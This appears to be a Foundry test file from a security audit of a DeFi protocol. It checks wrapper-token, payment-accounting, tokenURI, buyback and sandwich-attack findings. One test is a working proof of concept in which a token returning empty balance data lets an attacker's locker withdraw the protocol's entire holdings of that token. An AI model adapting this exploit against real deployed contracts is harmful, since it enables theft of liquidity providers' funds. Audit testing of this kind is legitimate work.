// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

// Prover 3: TokenWrapper (S1-S05/06/07), startPayments short return (D-D04, notes-f:8), RevenueBuybacks/tokenURI
// (S1-S08), LP deposit sandwich (A-D02), position salt truncation (?-D02).

import {Test, console2} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";
import {Core} from "../../../src/Core.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {IFlashAccountant} from "../../../src/interfaces/IFlashAccountant.sol";
import {Positions} from "../../../src/Positions.sol";
import {Orders} from "../../../src/Orders.sol";
import {Router} from "../../../src/Router.sol";
import {RevenueBuybacks} from "../../../src/RevenueBuybacks.sol";
import {TWAMM} from "../../../src/extensions/TWAMM.sol";
import {ITWAMM} from "../../../src/interfaces/extensions/ITWAMM.sol";
import {IOrders} from "../../../src/interfaces/IOrders.sol";
import {TokenWrapper} from "../../../src/TokenWrapper.sol";
import {TokenWrapperFactory} from "../../../src/TokenWrapperFactory.sol";
import {BaseLocker} from "../../../src/base/BaseLocker.sol";
import {FlashAccountantLib} from "../../../src/libraries/FlashAccountantLib.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {createConcentratedPoolConfig, createFullRangePoolConfig} from "../../../src/types/poolConfig.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {tickToSqrtRatio} from "../../../src/math/ticks.sol";
import {MIN_TICK, MAX_TICK, NATIVE_TOKEN_ADDRESS} from "../../../src/math/constants.sol";
import {EToken, WrapLocker} from "../E/EClaims.t.sol";

/// Token whose balanceOf can be switched (by anyone) to return success with ZERO bytes of data. Models a
/// non-standard token; everything else is a plain ERC20.
contract ShortReturnToken {
    mapping(address => uint256) internal _bal;
    mapping(address => mapping(address => uint256)) public allowance;
    bool public shortMode;

    function setShort(bool s) external {
        shortMode = s;
    }

    function mint(address to, uint256 a) external {
        _bal[to] += a;
    }

    function balanceOf(address a) external view returns (uint256) {
        if (shortMode) {
            assembly {
                return(0, 0)
            }
        }
        return _bal[a];
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        _bal[msg.sender] -= a;
        _bal[to] += a;
        return true;
    }

    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max) allowance[f][msg.sender] -= a;
        _bal[f] -= a;
        _bal[to] += a;
        return true;
    }
}

contract ShortPayLocker is BaseLocker {
    using FlashAccountantLib for *;

    constructor(IFlashAccountant c) BaseLocker(c) {}

    function go(ShortReturnToken t, address to) external returns (uint256 credited) {
        credited = abi.decode(lock(abi.encode(t, to)), (uint256));
    }

    function handleLockData(uint256, bytes memory data) internal override returns (bytes memory) {
        (ShortReturnToken t, address to) = abi.decode(data, (ShortReturnToken, address));
        t.setShort(true);
        (bool ok,) = address(ACCOUNTANT).call(abi.encodePacked(bytes4(0xf9b6a796), uint256(uint160(address(t)))));
        require(ok, "start");
        t.setShort(false);
        (bool ok2, bytes memory r) =
            address(ACCOUNTANT).call(abi.encodePacked(bytes4(0x12e103f1), uint256(uint160(address(t)))));
        require(ok2, "complete");
        uint256 credited = uint256(bytes32(r)) >> 128;
        ACCOUNTANT.withdraw(address(t), to, uint128(credited));
        return abi.encode(credited);
    }
}

/// Underlying without optional metadata
contract BareToken {
    mapping(address => uint256) public balanceOf;

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }
}

contract P3MiscTest is Test {
    Core core;
    Positions positions;
    Router router;
    EToken tA;
    EToken tB;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol");
    address attacker = makeAddr("attacker");

    event Transfer(address indexed from, address indexed to, uint256 amount);

    function setUp() public {
        vm.warp(1 << 20);
        core = new Core();
        positions = new Positions(ICore(payable(address(core))), address(this), 0, 0);
        router = new Router(ICore(payable(address(core))));
        EToken x = new EToken("X");
        EToken y = new EToken("Y");
        (tA, tB) = address(x) < address(y) ? (x, y) : (y, x);
    }

    // ---------------------------------------------------------------- TokenWrapper

    function _wrapper() internal returns (TokenWrapper w, WrapLocker locker) {
        TokenWrapperFactory f = new TokenWrapperFactory(ICore(payable(address(core))));
        w = f.deployWrapper(IERC20(address(tA)), block.timestamp + 30 days);
        locker = new WrapLocker(IFlashAccountant(payable(address(core))));
        tA.mint(address(locker), 10 ether);
        locker.wrap(w, 10 ether, alice);
    }

    // S1-S05: approve accepts zero / Core spender; no race protection (plain overwrite)
    function test_P3_S1_S05_approveZeroAndCore() public {
        (TokenWrapper w,) = _wrapper();
        vm.startPrank(alice);
        assertTrue(w.approve(address(0), 5));
        assertTrue(w.approve(address(core), 7));
        w.approve(bob, 3);
        w.approve(bob, 4); // plain overwrite
        vm.stopPrank();
        assertEq(w.allowance(alice, address(0)), 5);
        assertEq(w.allowance(alice, address(core)), 7);
        assertEq(w.allowance(alice, bob), 4);
        assertEq(w.allowance(address(core), bob), 0);
    }

    // S1-S06: wrong Transfer.from, transferFrom to 0 credits address(0), transfer to 0 burns but totalSupply unchanged
    function test_P3_S1_S06_transferFromEventAndZeroAddress() public {
        (TokenWrapper w,) = _wrapper();
        vm.prank(alice);
        w.approve(bob, 5 ether);

        vm.expectEmit(true, true, false, true, address(w));
        emit Transfer(bob, carol, 1 ether); // should be (alice, carol)
        vm.prank(bob);
        w.transferFrom(alice, carol, 1 ether);

        vm.prank(bob);
        w.transferFrom(alice, address(0), 1 ether);
        assertEq(w.balanceOf(address(0)), 1 ether, "transferFrom to 0 credits address(0)");

        vm.prank(alice);
        w.transfer(address(0), 2 ether);
        assertEq(w.balanceOf(address(0)), 1 ether, "transfer to 0 does not credit");
        uint256 sum = w.balanceOf(alice) + w.balanceOf(carol) + w.balanceOf(address(0));
        assertEq(sum, 8 ether);
        assertEq(w.totalSupply(), 10 ether, "totalSupply still counts the 2 ether burned by transfer(0)");
    }

    // S1-S07: metadata views revert for an underlying without metadata
    function test_P3_S1_S07_metadataReverts() public {
        TokenWrapperFactory f = new TokenWrapperFactory(ICore(payable(address(core))));
        BareToken bare = new BareToken();
        TokenWrapper w = f.deployWrapper(IERC20(address(bare)), block.timestamp + 30 days);
        vm.expectRevert();
        w.decimals();
        vm.expectRevert();
        w.name();
        vm.expectRevert();
        w.symbol();
    }

    // ---------------------------------------------------------------- startPayments short return

    // D-D04 / notes-f:8: balanceOf returning success with <32 bytes at startPayments records lastBalance 0, so
    // completePayments credits the ENTIRE Core balance of that token to the locker, which then withdraws it.
    function test_P3_D_D04_shortReturnCreditsWholeCoreBalance() public {
        ShortReturnToken s = new ShortReturnToken();
        (address t0, address t1) = address(s) < address(tB) ? (address(s), address(tB)) : (address(tB), address(s));
        PoolKey memory k = PoolKey({token0: t0, token1: t1, config: createConcentratedPoolConfig(0, 100, address(0))});
        core.initializePool(k, 0);
        address lp = makeAddr("lp");
        s.mint(lp, 1000e18);
        tB.mint(lp, 1000e18);
        vm.startPrank(lp);
        s.approve(address(positions), type(uint256).max);
        tB.approve(address(positions), type(uint256).max);
        positions.mintAndDeposit(k, -1000, 1000, 1000e18, 1000e18, 0);
        vm.stopPrank();
        uint256 coreBal = s.balanceOf(address(core));
        assertGt(coreBal, 900e18);

        ShortPayLocker l = new ShortPayLocker(IFlashAccountant(payable(address(core))));
        vm.prank(attacker);
        uint256 credited = l.go(s, attacker);
        console2.log("Core balance of token before", coreBal);
        console2.log("credited and withdrawn by attacker", credited);
        assertEq(credited, coreBal);
        assertEq(s.balanceOf(attacker), coreBal, "attacker took LP's tokens without paying");
        assertEq(s.balanceOf(address(core)), 0);
    }

    // ---------------------------------------------------------------- RevenueBuybacks / tokenURI

    function test_P3_S1_S08_tokenURINoExistenceCheckAndDocMismatch() public {
        string memory uri = positions.tokenURI(12345);
        console2.log(uri);
        assertEq(positions.baseUrl(), "");
        assertTrue(keccak256(bytes(uri)) != keccak256(bytes("12345")), "doc says only the id when baseUrl empty");
        vm.expectRevert();
        positions.ownerOf(12345); // token does not exist, tokenURI did not revert
    }

    function test_P3_S1_S08_revenueBuybacksSpendsDonatedEth() public {
        address twammAddr = address(uint160(0xD4) << 152 | uint160(0x1234));
        deployCodeTo("src/extensions/TWAMM.sol:TWAMM", abi.encode(core), twammAddr);
        Orders orders = new Orders(ICore(payable(address(core))), ITWAMM(twammAddr), address(this));
        uint64 fee = uint64((uint256(1) << 64) / 100);
        RevenueBuybacks rb = new RevenueBuybacks(address(this), IOrders(address(orders)), address(tB));
        rb.configure(NATIVE_TOKEN_ADDRESS, 3600, 600, fee);
        PoolKey memory k =
            PoolKey({token0: NATIVE_TOKEN_ADDRESS, token1: address(tB), config: createFullRangePoolConfig(fee, twammAddr)});
        core.initializePool(k, 0);
        address lp = makeAddr("lp");
        tB.mint(lp, 100e18);
        vm.deal(lp, 100e18);
        vm.startPrank(lp);
        tB.approve(address(positions), type(uint256).max);
        positions.mintAndDeposit{value: 100e18}(k, MIN_TICK, MAX_TICK, 100e18, 100e18, 0);
        vm.stopPrank();

        address donor = makeAddr("donor");
        vm.deal(donor, 1 ether);
        vm.prank(donor);
        (bool ok,) = address(rb).call{value: 1 ether}("");
        assertTrue(ok, "anyone can send ETH");
        vm.prank(makeAddr("anyone"));
        (, uint112 saleRate) = rb.roll(NATIVE_TOKEN_ADDRESS);
        assertGt(saleRate, 0);
        assertEq(address(rb).balance, 0, "entire balance put into the buyback order");
    }

    // ---------------------------------------------------------------- A-D02 deposit sandwich

    function _poolForSandwich() internal returns (PoolKey memory k) {
        k = PoolKey({token0: address(tA), token1: address(tB), config: createFullRangePoolConfig(0, address(0))});
        core.initializePool(k, 0);
        address[3] memory us = [makeAddr("lp"), alice, attacker];
        for (uint256 i; i < 3; i++) {
            tA.mint(us[i], 1e30);
            tB.mint(us[i], 1e30);
            vm.startPrank(us[i]);
            tA.approve(address(positions), type(uint256).max);
            tB.approve(address(positions), type(uint256).max);
            tA.approve(address(router), type(uint256).max);
            tB.approve(address(router), type(uint256).max);
            vm.stopPrank();
        }
        vm.prank(us[0]);
        positions.mintAndDeposit(k, MIN_TICK, MAX_TICK, 10_000e18, 10_000e18, 0);
    }

    function test_P3_A_D02_depositSandwichBoundedByMinLiquidity() public {
        PoolKey memory k = _poolForSandwich();
        // fair liquidity for 100/100 at price 1
        uint256 snap = vm.snapshotState();
        vm.prank(alice);
        (, uint128 fairL,,) = positions.mintAndDeposit(k, MIN_TICK, MAX_TICK, 100e18, 100e18, 0);
        vm.revertToState(snap);
        uint128 minL = fairL * 99 / 100;

        uint256 a0 = tA.balanceOf(attacker);
        uint256 a1 = tB.balanceOf(attacker);
        uint256 v0 = tA.balanceOf(alice);
        uint256 v1 = tB.balanceOf(alice);

        // front-run: push price up ~2% (token1 in)
        vm.prank(attacker);
        router.swap(k, true, int128(1_000e18), tickToSqrtRatio(19_900), 0, type(int256).min);
        // victim deposit with 1% liquidity tolerance passes
        vm.prank(alice);
        (uint256 id, uint128 L, uint128 p0, uint128 p1) = positions.mintAndDeposit(k, MIN_TICK, MAX_TICK, 100e18, 100e18, minL);
        // back-run: restore price
        vm.prank(attacker);
        router.swap(k, false, int128(1_000e18), tickToSqrtRatio(0), 0, type(int256).min);
        vm.prank(alice);
        positions.withdraw(id, k, MIN_TICK, MAX_TICK, L);

        int256 victimPnl = (int256(tA.balanceOf(alice)) - int256(v0)) + (int256(tB.balanceOf(alice)) - int256(v1));
        int256 attackerPnl = (int256(tA.balanceOf(attacker)) - int256(a0)) + (int256(tB.balanceOf(attacker)) - int256(a1));
        console2.log("victim liquidity / fair", L, fairL);
        console2.log("victim paid", p0, p1);
        console2.log("victim pnl (sum tokens, price~1)");
        console2.logInt(victimPnl);
        console2.log("attacker pnl");
        console2.logInt(attackerPnl);
        // loss bounded: less than 0.01% of the 200e18 deposit
        assertGt(victimPnl, -0.02e18);
    }

    // ---------------------------------------------------------------- ?-D02 salt truncation

    function test_P3_Q_D02_saltTruncationNoCollisionConstructible() public {
        // Ids are keccak(minter, salt, chainid, this); only an id pair equal in its low 192 bits would share a
        // position. Different minters/salts give different low bits; no pair can be chosen without ~2^96 work.
        uint256 id1 = positions.saltToId(alice, bytes32(uint256(1)));
        uint256 id2 = positions.saltToId(attacker, bytes32(uint256(1)));
        assertTrue(uint192(id1) != uint192(id2));
        for (uint256 i; i < 256; i++) {
            uint256 a = positions.saltToId(attacker, bytes32(i));
            assertTrue(uint192(a) != uint192(id1));
        }
    }
}
